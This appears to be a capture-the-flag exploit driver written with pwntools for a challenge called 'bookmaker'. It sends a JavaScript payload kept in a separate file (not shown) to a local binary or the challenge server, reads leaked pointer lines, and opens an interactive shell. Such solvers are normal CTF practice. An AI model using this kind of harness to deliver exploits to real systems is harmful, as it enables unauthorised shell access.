#!/usr/bin/env python3

from pwn import *

# context.log_level = "debug"

HOST = "challs.umdctf.io"
PORT = 30307

with open("exploit.js", "rb") as f:
    payload = f.read()

if args.LOCAL:
    io = process("./bookmaker")
else:
    io = remote(HOST, PORT)

# Send payload immediately — binary is silently reading stdin
log.info("Sending payload …")
io.send(payload)

# Now the binary will initialise JS, print the banner, run our script
io.recvuntil(b"fifth market :: local wagering terminal\n")
io.recvline()   # "globals: ..." line

# Our script prints three debug lines (wire_buf, callback_ptr, win_fn)
for _ in range(3):
    line = io.recvline()
    log.info(line.decode().strip())

# Expect the YES message right before interactive shell
io.recvuntil(b"market resolved YES:")
log.success("Got shell!")
io.interactive()